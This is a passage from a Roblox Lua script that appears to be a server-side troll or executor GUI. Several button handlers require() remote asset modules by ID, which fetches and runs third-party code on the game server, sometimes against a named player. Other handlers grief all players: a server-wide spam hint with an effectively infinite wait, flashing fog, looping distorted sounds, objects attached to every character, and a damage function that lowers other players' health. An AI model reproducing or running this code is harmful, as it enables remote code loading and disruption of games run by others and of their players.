script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(6599453106).load()
end)

end)

LocalScript17 = TextButton18:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript17
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

TextButton19 = Frame1:GetChildren()[15]
LocalScript18 = TextButton19:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript18
function click()
	repeat wait() until game:IsLoaded() and game:service("Players").LocalPlayer.Character ~= nil;
	wait(0.4) 
	for i, v in pairs(game:service("Players").LocalPlayer.Character:children()) do 
		if v ~= script then 
			v:Destroy() 
		end 
	end 

	local player = game:service("Players").LocalPlayer
	local mouse = player:GetMouse() 
	local cam = workspace.CurrentCamera 
	local char = player.Character 
	local Torsoz = char:findFirstChild("Torso") 
	local NV = Vector3.new() 
	local Main 
	local W,S = false,false 
	local DoublePress = {nil,0} 
	script.Parent = char 

	local TrailParts = {} 
	local Acceleration = 0.08 
	local Speed = 0 
	local MinSpeed = 0 
	local MaxSpeed = 3.2 
	local DesiredDirection = cam.CoordinateFrame.lookVector 
	local Direction = DesiredDirection 
	local Roll = 0 
	local AllowTrails = true 

	script.Name = "AdvFlight" 

	local P = Instance.new("Part") 
	P.Anchored = true 
	P.CanCollide = false 
	P.Name = "Part" 
	P.formFactor = "Custom" 
	P.Size = Vector3.new(0.2,0.2,0.2) 
	P.Locked = true 
	P.TopSurface = 10 
	P.BottomSurface = 10 
	P.FrontSurface = 10 
	P.BackSurface = 10 
	P.LeftSurface = 10 
	P.RightSurface = 10 
	P.Material = "Pebble" 
	P.BrickColor = BrickColor.new("White") 

	local shipp 
	local shadow 
	local campart 

	function RAY(pos, dir, startpos, endpos, distleft, collidedlist) 
		collidedlist = collidedlist or {char} 
		startpos = startpos or pos 
		distleft = distleft or dir.unit * dir.magnitude 
		endpos = endpos or pos + distleft 
		local ray = Ray.new(pos, distleft) 
		local hitz,enz = workspace:FindPartOnRayWithIgnoreList(ray, collidedlist) 
		if hitz ~= nil then 
			if hitz.CanCollide == false then 
				table.insert(collidedlist, hitz) 
				local newpos = enz 
				local newdistleft = distleft - (dir.unit * (pos - newpos).magnitude) 
				if newdistleft ~= NV then 
					return RAY(newpos-(dir*0.01), dir, startpos, endpos, newdistleft+(dir*0.01), collidedlist) 
				end 
			end 
		end 
		return hitz, enz, ray 
	end 

	function FindSurface(part, position) 
		local obj = part.CFrame:pointToObjectSpace(position) 
		local siz = part.Size/2 
		for i,v in pairs(Enum.NormalId:GetEnumItems()) do 
			local vec = Vector3.FromNormalId(v) 
			local wvec = part.CFrame:vectorToWorldSpace(vec) 
			local vz = (obj)/(siz*vec) 
			if (math.abs(vz.X-1) < 0.01 or math.abs(vz.Y-1) < 0.01 or math.abs(vz.Z-1) < 0.01) then
				return wvec,vec 
			end 
		end 
		if part.className == "WedgePart" then 
			return part.CFrame:vectorToWorldSpace(Vector3.new(0,0.707,-0.707)), Vector3.new(0,0.707,-0.707) 
		end 
	end 

	function HSV(H,S,V) 
		H = H % 360 
		local C = V * S 
		local H2 = H/60 
		local X = C * (1 - math.abs((H2 %2) -1)) 
		local color = Color3.new(0,0,0) 
		if H2 <= 0 then 
			color = Color3.new(C,0,0) 
		elseif 0 <= H2 and H2 <= 1 then 
			color = Color3.new(C,X,0) 
		elseif 1 <= H2 and H2 <= 2 then 
			color = Color3.new(X,C,0) 
		elseif 2 <= H2 and H2 <= 3 then 
			color = Color3.new(0,C,X) 
		elseif 3 <= H2 and H2 <= 4 then 
			color = Color3.new(0,X,C) 
		elseif 4 <= H2 and H2 <= 5 then 
			color = Color3.new(X,0,C) 
		elseif 5 <= H2 and H2 <= 6 then 
			color = Color3.new(C,0,X) 
		end 
		local m = V - C
		return Color3.new(color.r + m, color.g + m, color.b + m) 
	end 

	function Build(shiptype) 
		AllowTrails = true 
		for i, v in pairs(char:children()) do 
			if v.className == "Model" and v.Name == "Ship" then 
				v:remove() 
			end 
		end 
		for i, v in pairs(TrailParts) do 
			for _,V in pairs(v[3]) do 
				V:Destroy() 
			end 
		end 
		local mdl = Instance.new("Model", char) 
		mdl.Name = "Ship" 

		------------------------ Speeder Ship Type -----------------------------
		if shiptype == "Speeder" then 

			shipp = P:Clone() 
			shipp.Parent = mdl 
			shipp.Size = Vector3.new(1,1,2.2) 
			local shipwing1 = P:Clone() 
			shipwing1.Parent = mdl 
			shipwing1.Size = Vector3.new(0.6,1.2,2) 
			local mesh = Instance.new("SpecialMesh", shipwing1) 
			mesh.MeshType = "Wedge" 
			local shipwing2 = shipwing1:Clone() 
			shipwing2.Parent = mdl 
			campart = P:Clone() 
			campart.Transparency = 1 
			local shipwing21 = P:Clone() 
			shipwing21.Parent = mdl 
			shipwing21.Size = Vector3.new(0.32,1.1,2.6) 
			local mesh = Instance.new("SpecialMesh", shipwing21) 
			mesh.MeshType = "Wedge" 
			local shipwing22 = shipwing21:Clone() 
			shipwing22.Parent = mdl 
			campart = P:Clone() 
			campart.Transparency = 1 

			local shipwi = P:Clone() 
			shipwi.Parent = mdl 
			shipwi.Size = Vector3.new(1,1,1.2) 
			local mesh = Instance.new("SpecialMesh", shipwi) 
			mesh.MeshType = "Wedge" 
			local shipwi2 = P:Clone() 
			shipwi2.Parent = mdl 
			shipwi2.Size = Vector3.new(0.7,0.7,0.84) 
			shipwi2.Material = "SmoothPlastic" 
			shipwi2.BrickColor = BrickColor.new("Pastel blue") 
			shipwi2.Reflectance = 0.6 
			local mesh = Instance.new("SpecialMesh", shipwi2) 
			mesh.MeshType = "Wedge" 

			shadow = P:Clone() 
			shadow.Parent = mdl 
			shadow.Name = "Shadow" 
			shadow.Material = "SmoothPlastic" 
			shadow.BrickColor = BrickColor.new("Really black") 
			local mesh = Instance.new("SpecialMesh",shadow) 
			mesh.MeshType = "Sphere" 

			TrailParts = {} 
			table.insert(TrailParts,{shipp,1,{},cam.CoordinateFrame.p,CFrame.new(0,0,1),0.5,18}) 
			table.insert(TrailParts,{shipwing1,1,{},cam.CoordinateFrame.p,CFrame.new(0,0.45,1),0.3,15}) 
			table.insert(TrailParts,{shipwing2,1,{},cam.CoordinateFrame.p,CFrame.new(0,0.45,1),0.3,15}) 
			for _, V in pairs(TrailParts) do 
				for i = 1, V[7] do 
					local p = P:Clone() 
					local mesh = Instance.new("SpecialMesh", p) 
					mesh.MeshId = "http://www.roblox.com/asset/?id=9856898" 
					mesh.TextureId = "http://www.roblox.com/asset/?id=48358980" 
					p.BrickColor = BrickColor.new("Dark stone grey") 
					table.insert(V[3],p) 
				end 
			end 

			function ReposParts() 
				shipwing1.CFrame = shipp.CFrame * CFrame.new(-1.1,-0.195,-0.14) * CFrame.Angles(0,0,math.pi/2) 
				shipwing2.CFrame = shipp.CFrame * CFrame.new(1.1,-0.195,-0.14) * CFrame.Angles(0,0,-math.pi/2) 
				shipwing21.CFrame = shipp.CFrame * CFrame.new(-1.05,-0.34,-0.45) * CFrame.Angles(0,0,math.pi/2) 
				shipwing22.CFrame = shipp.CFrame * CFrame.new(1.05,-0.34,-0.45) * CFrame.Angles(0,0,-math.pi/2) 
				shipwi.CFrame = shipp.CFrame * CFrame.new(0,0,-1.7) 
				shipwi2.CFrame = shipwi.CFrame * CFrame.new(0,0.015,-0.015) 
				campart.CFrame = shipp.CFrame + Vector3.new(0,1.5,0) 
			end 
			cam.CameraSubject = campart 
			cam.CameraType = "Track" 

			shipp.CFrame = CFrame.new(NV,Direction) + cam.CoordinateFrame.p 
			ReposParts() 

		end 

		AllowTrails = true 
	end 
	Build("Speeder") 

	function B1D() 
		Build("Speeder") 
	end 

	function RollThatSht(direc) 
		if Roll == 0 then 
			for i = 1, 50 do 
				Roll = (-360 + math.cos(math.pi/50*i) * 360) * direc 
				wait(0.02) 
			end 
			Roll = 0 
		end 
	end 

	function KD(key) 
		if key == "w" then 
			W = true 
		elseif key == "s" then 
			S = true 
		end 

		local rollpls = 0 
		if key == DoublePress[1] and tick() - DoublePress[2] < 0.32 then 
			DoublePress = {nil,0} 
			if key == "a" then 
				rollpls = -1 
			elseif key == "d" then 
				rollpls = 1 
			end 
		end 

		DoublePress = {key,tick()} 
		if rollpls ~= 0 then 
			RollThatSht(rollpls) 
		end 
	end 

	function KU(key) 
		if key == "w" then 
			W = false 
		elseif key == "s" then 
			S = false 
		end 
	end 

	function Equip() 
	end 

	function Unequip() 
	end 

	mouse.Icon = "rbxasset://textures\\GunCursor.png" 
	mouse.Button1Down:connect(B1D) 
	mouse.KeyDown:connect(KD) 
	mouse.KeyUp:connect(KU) 



	local count = 0 
	local hue = 0 
	--game:GetService("RunService").Stepped:connect(function() 
	while wait(0.02) do 

		------ Speed --------
		local valu = (0.002*MaxSpeed) + ((Speed/MaxSpeed)*Acceleration)
		if W == true then 
			Speed = Speed + valu 
		elseif S == true then 
			Speed = Speed - valu 
		end 
		if Speed > MaxSpeed then 
			Speed = MaxSpeed 
		elseif Speed < MinSpeed then 
			Speed = MinSpeed 
		end 

		------ left/right tilt ---------
		local target = 180 + math.floor(math.deg(math.atan2(DesiredDirection.x,DesiredDirection.z))) 
		local current = 180 + math.floor(math.deg(math.atan2(Direction.x,Direction.z))) 
		local swing = 0 
		if math.abs(math.abs(current-target) - 360) > math.abs(target-current) then 
			swing = target-current 
		else 
			swing = (current > target and -(math.abs(current-target) - 360)) or (current < target and math.abs(current-target) - 360) 
		end 

		DesiredDirection = cam.CoordinateFrame.lookVector 
		------ direction smoothening ------ 
		local dir = DesiredDirection.unit 
		if Direction ~= dir then 
			if (Direction - dir).magnitude < 0.01 then 
				Direction = dir 
			else 
				local dist = ((dir - Direction).unit * (dir - Direction).magnitude) /10 
				Direction = (Direction + dist).unit 
			end 
		end 

		shipp.CFrame = (CFrame.new(NV,Direction) + shipp.Position + (Direction.unit * Speed)) * CFrame.Angles(0,0,math.rad(Roll) + math.rad(swing/2)) 
		ReposParts() 

		------ shadow ------
		local ghitz, genz = RAY(shipp.Position,Vector3.new(0,-26,0)) 
		local angles = CFrame.new() 
		if ghitz ~= nil and ghitz.className ~= "Terrain" and ((ghitz.className == "Part" and ghitz.Shape == Enum.PartType.Block) or (ghitz.className ~= "Part" and ghitz:IsA("BasePart"))) then 
			local wvec,vec = FindSurface(ghitz,genz) 
			angles = CFrame.new(NV,wvec) * CFrame.Angles(-math.pi/2,0,0) 
		elseif ghitz ~= nil and (ghitz.className == "Part" and ghitz.Shape == Enum.PartType.Ball) then 
			angles = (CFrame.new(ghitz.Position, genz) - ghitz.Position) * CFrame.Angles(-math.pi/2,0,0) 
		end 
		shadow.CFrame = CFrame.new(genz) * angles 
		shadow.Transparency = 0.5 + (((shipp.Position - genz).magnitude /26)*0.5)
		shadow.Mesh.Scale = (Vector3.new(4.4,0.25,4.4) * 5) * (1-(shipp.Position - genz).magnitude /26)

		------- Trails ----------------------- 
		if AllowTrails == true then 
			count = (count+1)%1 
			hue = (hue+1) % 360
			local rgb = HSV(hue,0.65,0.85) 
			for _,v in pairs(TrailParts) do 
				local to = (v[1].CFrame * v[5]).p
				if Speed > MinSpeed + 0.2 then 
					v[2] = (v[2]%#v[3]) + 1 
					v[3][v[2]].CFrame = CFrame.new((v[4] + to)/2,to) * CFrame.Angles(math.pi/2,math.rad(Roll) + math.rad(swing/2),0) 
					v[3][v[2]].Mesh.Scale = Vector3.new(v[6],(v[4] - to).magnitude*2,v[6]) 
					v[3][v[2]].Mesh.VertexColor = Vector3.new(rgb.r,rgb.g,rgb.b) 
					v[3][v[2]].Transparency = 0.15 
					v[3][v[2]].Parent = game.Players.LocalPlayer.Character
				else 
					v[2] = (v[2]%#v[3]) + 1 
					v[3][v[2]].Parent = nil 
				end 

				v[4] = to 
			end 
		end 

	end 
	--end) 

	-- 138098590 -- plane destroyed sound 
	-- 133082569 -- propeller 2 
	-- 135645246 -- propeller 1 
--[[ Possible Game names 
Aeroscape
Airbound
Aerialtude
]]
end

script.Parent.MouseButton1Down:connect(click)

end)

TextButton20 = Frame1:GetChildren()[16]
Script22 = TextButton20:FindFirstChild("Script")
task.spawn(function()
    local script = Script22
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(2845929020).ooga(plr.Name)
end)


end)

LocalScript19 = TextButton20:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript19
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

TextButton21 = Frame1:GetChildren()[17]
Script23 = TextButton21:FindFirstChild("Script")
task.spawn(function()
    local script = Script23
script.Parent.MouseButton1Click:Connect(function()
	local p = game:GetService("Players")
	local function c(k) 
		if not (k and k:FindFirstChild("HumanoidRootPart")) then return end
		local h = Instance.new("Part", k) h.BrickColor = BrickColor.new(333) h.Reflectance = .5 h.Anchored = true h.CanCollide = false h.Size = Vector3.new(1,1,1)
		local m = Instance.new("SpecialMesh", h) m.MeshType = Enum.MeshType.FileMesh m.MeshId = "rbxassetid://111820358" m.Scale = Vector3.new(8,8,8)
		local e = Instance.new("ParticleEmitter", h) e.Size = NumberSequence.new(.75) e.Texture = "rbxassetid://331959655" e.Transparency = NumberSequence.new(.5) e.Acceleration = Vector3.new(0, -20, 0) e.EmissionDirection = Enum.NormalId.Bottom e.Rate = 30 e.Rotation = NumberRange.new(0,360) e.RotSpeed = NumberRange.new(0,15) e.Speed = NumberRange.new(3,5) e.VelocitySpread = 80
		task.spawn(function() while k and k:FindFirstChild("HumanoidRootPart") do h.CFrame = k.HumanoidRootPart.CFrame + Vector3.new(0,20,0) task.wait() end end)
	end
	for _,v in pairs(p:GetPlayers()) do if v.Character then c(v.Character) end v.CharacterAdded:Connect(c) end
	p.PlayerAdded:Connect(function(v) v.CharacterAdded:Connect(c) end)
end)

end)

TextButton22 = Frame1:GetChildren()[18]
Script24 = TextButton22:FindFirstChild("Script")
task.spawn(function()
    local script = Script24
function click()
	basics = {Color3.new(255/255,0/255,0/255),Color3.new(255/255,85/255,0/255),Color3.new(218/255,218/255,0/255),Color3.new(0/255,190/255,0/255),Color3.new(0/255,85/255,255/255),Color3.new(0/255,0/255,127/255),Color3.new(170/255,0/255,255/255),Color3.new(0/255,204/255,204/255),Color3.new(255/255,85/255,127/255),Color3.new(0/255,0/255,0/255),Color3.new(255/255,255/255,255/255)}
	game.Lighting.FogStart = 25
	game.Lighting.FogEnd = 300
	while true do
		wait(0.5)
		game.Lighting.FogColor = basics[math.random(1,#basics)]
	end
end

script.Parent.MouseButton1Down:connect(click)

end)

TextButton23 = Frame1:GetChildren()[19]
Script25 = TextButton23:FindFirstChild("Script")
task.spawn(function()
    local script = Script25
script.Parent.MouseButton1Click:Connect(function()
	local H = Instance.new("Hint", game.Workspace)
	H.Parent = game.Workspace
	H.Text = ("CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA CHINA ")
	wait(999999999999999999999)
	H:Destroy()
end)

end)

TextButton24 = Frame1:GetChildren()[20]
LocalScript20 = TextButton24:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript20
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireServer()
end)

end)

Script26 = TextButton24:FindFirstChild("Script")
task.spawn(function()
    local script = Script26
script.Parent.RemoteEvent.OnServerEvent:Connect(function(plr)
	require(75329201972512).Hammer(plr.Name)
end)


end)

TextButton25 = Frame1:GetChildren()[21]
Script27 = TextButton25:FindFirstChild("Script")
task.spawn(function()
    local script = Script27
script.Parent.MouseButton1Click:Connect(function()
	local workspace = game:GetService("Workspace")

	-- 
	local function playSound(soundId, loop, pitch, volume)
		local sound = Instance.new("Sound")
		sound.SoundId = "rbxassetid://" .. soundId
		sound.Parent = workspace
		sound.Looped = loop
		sound.Pitch = pitch
		sound.Volume = volume  -- 
		sound:Play()
		return sound
	end

	-- 
	local soundIds = {
		72141332532439,  --
		86140257759613,   -- 
		106583245385825,  -- 
		99516782375219,   -- 
		138305537168202,  -- 
		75436219824043,   --
	}

	-- 
	local fixedPitch = 0.226  --
	local fixedVolume = 1  -- 

	-- 
	while true do
		for i, soundId in ipairs(soundIds) do
			local sound = playSound(soundId, false, fixedPitch, fixedVolume)  --

			-- 
			repeat
				wait(0.1)  -- 
			until not sound.IsPlaying  -- 
		end
	end
end)

end)

TextButton26 = Frame1:GetChildren()[22]
LocalScript21 = TextButton26:FindFirstChild("LocalScript")
task.spawn(function()
    local script = LocalScript21
script.Parent.MouseButton1Click:Connect(function()
	Player=game:GetService("Players").LocalPlayer
	Character=Player.Character 
	PlayerGui=Player.PlayerGui
	Backpack=Player.Backpack 
	Torso=Character.Torso 
	Head=Character.Head 
	Humanoid=Character.Humanoid
	m=Instance.new('Model',Character)
	LeftArm=Character["Left Arm"] 
	LeftLeg=Character["Left Leg"] 
	RightArm=Character["Right Arm"] 
	RightLeg=Character["Right Leg"] 
	LS=Torso["Left Shoulder"] 
	LH=Torso["Left Hip"] 
	RS=Torso["Right Shoulder"] 
	RH=Torso["Right Hip"] 
	Face = Head.face
	Neck=Torso.Neck
	it=Instance.new
	attacktype=1
	vt=Vector3.new
	cf=CFrame.new
	euler=CFrame.fromEulerAnglesXYZ
	angles=CFrame.Angles
	cloaked=false
	necko=cf(0, 1, 0, -1, -0, -0, 0, 0, 1, 0, 1, 0)
	necko2=cf(0, -0.5, 0, -1, -0, -0, 0, 0, 1, 0, 1, 0)
	LHC0=cf(-1,-1,0,-0,-0,-1,0,1,0,1,0,0)
	LHC1=cf(-0.5,1,0,-0,-0,-1,0,1,0,1,0,0)
	RHC0=cf(1,-1,0,0,0,1,0,1,0,-1,-0,-0)
	RHC1=cf(0.5,1,0,0,0,1,0,1,0,-1,-0,-0)
	RootPart=Character.HumanoidRootPart
	RootJoint=RootPart.RootJoint
	RootCF=euler(-1.57,0,3.14)
	attack = false 
	attackdebounce = false 
	deb=false
	equipped=true
	hand=false
	MMouse=nil
	combo=0
	mana=0
	trispeed=.2
	attackmode='none'
	local idle=0
	local Anim="Idle"
	local Effects={}
	local gun=false
	local shoot=false
	player=nil 
	mana=0

	mouse=Player:GetMouse()
	--save shoulders 
	RSH, LSH=nil, nil 
	--welds 
	RW, LW=Instance.new("Weld"), Instance.new("Weld") 
	RW.Name="Right Shoulder" LW.Name="Left Shoulder"
	LH=Torso["Left Hip"]
	RH=Torso["Right Hip"]
	TorsoColor=Torso.BrickColor
	function NoOutline(Part)
		Part.TopSurface,Part.BottomSurface,Part.LeftSurface,Part.RightSurface,Part.FrontSurface,Part.BackSurface = 10,10,10,10,10,10
	end
	player=Player 
	ch=Character
	RSH=ch.Torso["Right Shoulder"] 
	LSH=ch.Torso["Left Shoulder"] 
	-- 
	RSH.Parent=nil 
	LSH.Parent=nil 
	-- 
	RW.Name="Right Shoulder"
	RW.Part0=ch.Torso 
	RW.C0=cf(1.5, 0.5, 0) --* CFrame.fromEulerAnglesXYZ(1.3, 0, -0.5) 
	RW.C1=cf(0, 0.5, 0) 
	RW.Part1=ch["Right Arm"] 
	RW.Parent=ch.Torso 
	-- 
	LW.Name="Left Shoulder"
	LW.Part0=ch.Torso 
	LW.C0=cf(-1.5, 0.5, 0) --* CFrame.fromEulerAnglesXYZ(1.7, 0, 0.8) 
	LW.C1=cf(0, 0.5, 0) 
	LW.Part1=ch["Left Arm"] 
	LW.Parent=ch.Torso 


	local function weldBetween(a, b)
		local weldd = Instance.new("ManualWeld")
		weldd.Part0 = a
		weldd.Part1 = b
		weldd.C0 = CFrame.new()
		weldd.C1 = b.CFrame:inverse() * a.CFrame
		weldd.Parent = a
		return weldd
	end

	function swait(num)
		if num==0 or num==nil then
			game:service'RunService'.Heartbeat:wait(0)
		else
			for i=0,num do
				game:service'RunService'.Heartbeat:wait(0)
			end
		end
	end

	function nooutline(part)
		part.TopSurface,part.BottomSurface,part.LeftSurface,part.RightSurface,part.FrontSurface,part.BackSurface = 10,10,10,10,10,10
	end

	function part(formfactor,parent,material,reflectance,transparency,brickcolor,name,size)
		local fp=it("Part")
		fp.formFactor=formfactor
		fp.Parent=parent
		fp.Reflectance=reflectance
		fp.Transparency=transparency
		fp.CanCollide=false
		fp.Locked=true
		fp.BrickColor=BrickColor.new(tostring(brickcolor))
		fp.Name=name
		fp.Size=size
		fp.Position=Character.Torso.Position
		nooutline(fp)
		fp.Material=material
		fp:BreakJoints()
		return fp
	end

	function mesh(Mesh,part,meshtype,meshid,offset,scale)
		local mesh=it(Mesh)
		mesh.Parent=part
		if Mesh=="SpecialMesh" then
			mesh.MeshType=meshtype
			mesh.MeshId=meshid
		end
		mesh.Offset=offset
		mesh.Scale=scale
		return mesh
	end

	function weld(parent,part0,part1,c0,c1)
		local weld=it("Weld")
		weld.Parent=parent
		weld.Part0=part0
		weld.Part1=part1
		weld.C0=c0
		weld.C1=c1
		return weld
	end


	local function CFrameFromTopBack(at, top, back)
		local right = top:Cross(back)
		return CFrame.new(at.x, at.y, at.z,
			right.x, top.x, back.x,
			right.y, top.y, back.y,
			right.z, top.z, back.z)
	end

	function Triangle(a, b, c)
		local edg1 = (c-a):Dot((b-a).unit)
		local edg2 = (a-b):Dot((c-b).unit)
		local edg3 = (b-c):Dot((a-c).unit)
		if edg1 <= (b-a).magnitude and edg1 >= 0 then
			a, b, c = a, b, c
		elseif edg2 <= (c-b).magnitude and edg2 >= 0 then
			a, b, c = b, c, a
		elseif edg3 <= (a-c).magnitude and edg3 >= 0 then
			a, b, c = c, a, b
		else
			assert(false, "unreachable")
		end

		local len1 = (c-a):Dot((b-a).unit)
		local len2 = (b-a).magnitude - len1
		local width = (a + (b-a).unit*len1 - c).magnitude

		local maincf = CFrameFromTopBack(a, (b-a):Cross(c-b).unit, -(b-a).unit)

		local list = {}

		if len1 > 0.01 then
			local w1 = Instance.new('WedgePart', m)
			game:GetService("Debris"):AddItem(w1,5)
			w1.Material = "SmoothPlastic"
			w1.FormFactor = 'Custom'
			w1.BrickColor = BrickColor.new("Really red")
			w1.Transparency = 0
			w1.Reflectance = 0
			w1.Material = "Neon"
			w1.CanCollide = false
			NoOutline(w1)
			local sz = Vector3.new(0.2, width, len1)
			w1.Size = sz
			local sp = Instance.new("SpecialMesh",w1)
			sp.MeshType = "Wedge"
			sp.Scale = Vector3.new(0,1,1) * sz/w1.Size
			w1:BreakJoints()
			w1.Anchored = true
			w1.Parent = workspace
			w1.Transparency = 0.7
			table.insert(Effects,{w1,"Disappear",.01})
			w1.CFrame = maincf*CFrame.Angles(math.pi,0,math.pi/2)*CFrame.new(0,width/2,len1/2)
			table.insert(list,w1)
		end

		if len2 > 0.01 then
			local w2 = Instance.new('WedgePart', m)
			game:GetService("Debris"):AddItem(w2,5)
			w2.Material = "SmoothPlastic"
			w2.FormFactor = 'Custom'
			w2.BrickColor = BrickColor.new("Really red")
			w2.Transparency = 0
			w2.Reflectance = 0
			w2.Material = "Neon"
			w2.CanCollide = false
			NoOutline(w2)
			local sz = Vector3.new(0.2, width, len2)
			w2.Size = sz
			local sp = Instance.new("SpecialMesh",w2)
			sp.MeshType = "Wedge"
			sp.Scale = Vector3.new(0,1,1) * sz/w2.Size
			w2:BreakJoints()
			w2.Anchored = true
			w2.Parent = workspace
			w2.Transparency = 0.7
			table.insert(Effects,{w2,"Disappear",.01})
			w2.CFrame = maincf*CFrame.Angles(math.pi,math.pi,-math.pi/2)*CFrame.new(0,width/2,-len1 - len2/2)
			table.insert(list,w2)
		end
		return unpack(list)
	end


	so = function(id,par,vol,pit) 
		coroutine.resume(coroutine.create(function()
			local sou = Instance.new("Sound",par or workspace)
			sou.Volume=vol
			sou.Pitch=pit or 1
			sou.SoundId=id
			swait() 
			sou:play() 
			game:GetService("Debris"):AddItem(sou,6)
		end))
	end

	function clerp(a,b,t) 
		local qa = {QuaternionFromCFrame(a)}
		local qb = {QuaternionFromCFrame(b)} 
		local ax, ay, az = a.x, a.y, a.z 
		local bx, by, bz = b.x, b.y, b.z
		local _t = 1-t
		return QuaternionToCFrame(_t*ax + t*bx, _t*ay + t*by, _t*az + t*bz,QuaternionSlerp(qa, qb, t)) 
	end 

	function QuaternionFromCFrame(cf) 
		local mx, my, mz, m00, m01, m02, m10, m11, m12, m20, m21, m22 = cf:components() 
		local trace = m00 + m11 + m22 
		if trace > 0 then 
			local s = math.sqrt(1 + trace) 
			local recip = 0.5/s 
			return (m21-m12)*recip, (m02-m20)*recip, (m10-m01)*recip, s*0.5 
		else 
			local i = 0 
			if m11 > m00 then
				i = 1
			end
			if m22 > (i == 0 and m00 or m11) then 
				i = 2 
			end 
			if i == 0 then 
				local s = math.sqrt(m00-m11-m22+1) 
				local recip = 0.5/s 
				return 0.5*s, (m10+m01)*recip, (m20+m02)*recip, (m21-m12)*recip 
			elseif i == 1 then 
				local s = math.sqrt(m11-m22-m00+1) 
				local recip = 0.5/s 
				return (m01+m10)*recip, 0.5*s, (m21+m12)*recip, (m02-m20)*recip 
			elseif i == 2 then 
				local s = math.sqrt(m22-m00-m11+1) 
				local recip = 0.5/s return (m02+m20)*recip, (m12+m21)*recip, 0.5*s, (m10-m01)*recip 
			end 
		end 
	end

	function QuaternionToCFrame(px, py, pz, x, y, z, w) 
		local xs, ys, zs = x + x, y + y, z + z 
		local wx, wy, wz = w*xs, w*ys, w*zs 
		local xx = x*xs 
		local xy = x*ys 
		local xz = x*zs 
		local yy = y*ys 
		local yz = y*zs 
		local zz = z*zs 
		return CFrame.new(px, py, pz,1-(yy+zz), xy - wz, xz + wy,xy + wz, 1-(xx+zz), yz - wx, xz - wy, yz + wx, 1-(xx+yy)) 
	end

	function QuaternionSlerp(a, b, t) 
		local cosTheta = a[1]*b[1] + a[2]*b[2] + a[3]*b[3] + a[4]*b[4] 
		local startInterp, finishInterp; 
		if cosTheta >= 0.0001 then 
			if (1 - cosTheta) > 0.0001 then 
				local theta = math.acos(cosTheta) 
				local invSinTheta = 1/math.sin(theta) 
				startInterp = math.sin((1-t)*theta)*invSinTheta 
				finishInterp = math.sin(t*theta)*invSinTheta  
			else 
				startInterp = 1-t 
				finishInterp = t 
			end 
		else 
			if (1+cosTheta) > 0.0001 then 
				local theta = math.acos(-cosTheta) 
				local invSinTheta = 1/math.sin(theta) 
				startInterp = math.sin((t-1)*theta)*invSinTheta 
				finishInterp = math.sin(t*theta)*invSinTheta 
			else 
				startInterp = t-1 
				finishInterp = t 
			end 
		end 
		return a[1]*startInterp + b[1]*finishInterp, a[2]*startInterp + b[2]*finishInterp, a[3]*startInterp + b[3]*finishInterp, a[4]*startInterp + b[4]*finishInterp 
	end

	function rayCast(Pos, Dir, Max, Ignore)  -- Origin Position , Direction, MaxDistance , IgnoreDescendants
		return game:service("Workspace"):FindPartOnRay(Ray.new(Pos, Dir.unit * (Max or 999.999)), Ignore) 
	end 

	local function CFrameFromTopBack(at, top, back)
		local right = top:Cross(back)
		return CFrame.new(at.x, at.y, at.z,
			right.x, top.x, back.x,
			right.y, top.y, back.y,
			right.z, top.z, back.z)
	end

	--Example: Torso.Weld.C0 = clerp(Torso.Weld.C0, CFrame.new(0, 0, 0) * CFrame.Angles(math.rad(0), math.rad(0), math.rad(0)), 0.4)


	function rayCast(Pos, Dir, Max, Ignore)  -- Origin Position , Direction, MaxDistance , IgnoreDescendants
		return game:service("Workspace"):FindPartOnRay(Ray.new(Pos, Dir.unit * (Max or 999.999)), Ignore) 
	end 

	Damagefunc=function(Part,hit,minim,maxim,knockback,Type,Property,Delay,KnockbackType,decreaseblock)
		if hit.Parent==nil then
			return
		end
		local h=hit.Parent:FindFirstChild("Humanoid")
		for _,v in pairs(hit.Parent:children()) do
			if v:IsA("Humanoid") then
				h=v
			end
		end
		if hit.Parent.Parent:FindFirstChild("Torso")~=nil then
			h=hit.Parent.Parent:FindFirstChild("Humanoid")
		end
		if hit.Parent.className=="Hat" then
			hit=hit.Parent.Parent:findFirstChild("Head")
		end
		if h~=nil and hit.Parent.Name~=Character.Name and hit.Parent:FindFirstChild("Torso")~=nil then
			if hit.Parent:findFirstChild("DebounceHit")~=nil then if hit.Parent.DebounceHit.Value==true then return end end
        --[[                if game.Players:GetPlayerFromCharacter(hit.Parent)~=nil then
                        return
                end]]
			--                        hs(hit,1.2) 
			local c=Instance.new("ObjectValue")
			c.Name="creator"
			c.Value=game:service("Players").LocalPlayer
			c.Parent=h
			game:GetService("Debris"):AddItem(c,.5)
			local Damage=math.random(minim,maxim)
			--                h:TakeDamage(Damage)
			local  blocked=false
			local  block=hit.Parent:findFirstChild("Block")
			if block~=nil then
				print(block.className)
				if block.className=="NumberValue" then
					if block.Value>0 then
						blocked=true
						if decreaseblock==nil then
							block.Value=block.Value-1
						end
					end
				end
				if block.className=="IntValue" then
					if block.Value>0 then
						blocked=true
						if decreaseblock~=nil then
							block.Value=block.Value-1
						end
					end
				end
			end
			if blocked==false then
				--                h:TakeDamage(Damage)
				h.Health=h.Health-Damage
				ShowDamage((Part.CFrame * CFrame.new(0, 0, (Part.Size.Z / 2)).p + Vector3.new(0, 1.5, 0)), -Damage, 1.5, Part.BrickColor.Color)
			else
				h.Health=h.Health-(Damage/2)
